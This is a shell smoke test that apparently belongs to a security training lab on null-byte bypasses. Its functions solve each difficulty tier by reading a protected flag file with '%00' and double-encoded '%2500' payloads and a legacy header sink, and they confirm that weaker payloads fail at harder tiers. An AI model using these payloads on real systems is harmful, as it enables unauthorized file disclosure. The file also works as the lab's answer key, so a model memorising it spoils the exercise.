# Smoke test for lab 15 — Null Byte Bypass. Sourced by labs/smoke-test.sh.
#
# The reader GET /api/read?doc=<name> APPENDS ".txt" before reading, so a non-report file
# (secret.cfg, holding the flag) is meant to be unreadable. Each tier is beaten by defeating the
# appended extension with a null-byte trick; low/medium/high must capture the flag, impossible none.
SMOKE_CASES="low:flag medium:flag high:flag impossible:noflag"
# Negatives: a weaker technique at a stronger tier must be BLOCKED (no flag).
#   medium: the low payload (raw %00) is stripped away → reads secret.cfg.txt → no flag.
#   high:   the medium payload (%2500) is fully decoded + stripped → reads secret.cfg.txt → no flag.
SMOKE_NEG="medium high"

JAR="/tmp/zaplab15_jar_$$"
_flag() { grep -oE 'FLAG\{[^}]+\}' | head -1; }

_login_demo() { # base_url
  curl -s -c "$JAR" -o /dev/null -X POST "$1/api/login" \
    -H 'content-type: application/json' --data '{"username":"demo","password":"demo123"}'
}

# Read via the query param (value placed verbatim so percent-encoding survives — Fastify decodes once).
_read() { curl -s -b "$JAR" "$1/api/read?doc=$2"; }
# Read via the legacy X-Report-Name header (the forgotten sink at the high tier).
_read_hdr() { curl -s -b "$JAR" -H "X-Report-Name: $2" "$1/api/read"; }

smoke_solve() { # base_url level
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    low)    _read "$B" 'secret.cfg%00'   | _flag ;;   # legacy null-byte truncation
    medium) _read "$B" 'secret.cfg%2500' | _flag ;;   # double-encoded null revived by 2nd decode
    high|impossible)
            _read_hdr "$B" 'secret.cfg%00' | _flag ;; # forgotten X-Report-Name header sink
  esac
}

smoke_block() { # base_url level — a weaker technique that MUST be blocked at this tier
  local B="$1" level="$2"
  _login_demo "$B"
  case "$level" in
    medium) _read "$B" 'secret.cfg%00'   | _flag ;;   # low technique → null stripped → no flag
    high)   _read "$B" 'secret.cfg%2500' | _flag ;;   # medium technique → fully decoded+stripped → no flag
  esac
}
